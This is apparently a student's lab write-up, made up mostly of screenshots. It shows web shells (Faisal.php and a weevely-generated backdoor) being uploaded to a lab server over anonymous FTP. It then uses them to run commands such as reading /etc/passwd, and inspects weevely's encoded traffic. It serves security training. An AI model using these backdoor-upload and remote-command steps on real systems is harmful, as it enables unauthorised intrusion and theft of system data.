
![image](https://user-images.githubusercontent.com/60196040/132726590-6fb4ade6-5c2b-4f42-af88-6e8fd77c13f0.png)

> I log in to `ftp -i 10.0.5.25` as `anonymous` and put the Faisal.php backdoor.

![image](https://user-images.githubusercontent.com/60196040/139754633-b851027a-1d45-4a0d-9e2b-6d3da628aa5a.png)



![image](https://user-images.githubusercontent.com/60196040/132727392-7353d589-d8cf-40a5-b34e-ee30c932cd31.png)


I run `http://10.0.5.25/upload/Faisal.php?cmd=cat+/etc/passwd` throw the google chrome to get the etc/passwd file 

![image](https://user-images.githubusercontent.com/60196040/139754229-4c3f323f-b6f6-4c37-8817-94f20c8208b9.png)












![image](https://user-images.githubusercontent.com/60196040/132727933-ea3bcc75-0ba6-41a3-a1b1-e28caf208443.png)


`sudo weevely generate 123 /home/champuser/Desktop/week9/backdoorfaisal.php`

![image](https://user-images.githubusercontent.com/60196040/139754164-24f95421-1f2d-41e8-b912-0fffa44c7221.png)





![image](https://user-images.githubusercontent.com/60196040/132728186-af5721c6-e115-45e3-b33b-7c2872bc2d83.png)

> I log in to `ftp -i 10.0.5.25` as `anonymous` and put the backdoorfaisal.php.

![image](https://user-images.githubusercontent.com/60196040/139755294-006f6d34-1858-4e69-ab24-5ff0be8ba157.png)




![image](https://user-images.githubusercontent.com/60196040/132728622-ea9f33da-1c8e-4f37-b9dd-872a7ee3c144.png)

Now im ready to run `weevely http://10.0.5.25/upload/backdoorfaisal.php 123`


![image](https://user-images.githubusercontent.com/60196040/139755581-214dc56b-8330-41b2-885a-c1dea3dd5f65.png)
![image](https://user-images.githubusercontent.com/60196040/139755651-a970ecc7-3e25-48a7-97f2-f33c057cf76f.png)
 
> This is the `encoded tcp stream from a weevely dump of /etc/passwd`

![image](https://user-images.githubusercontent.com/60196040/139756103-b7fb6d50-8e8f-4701-ac73-c8d3b54fce25.png)
























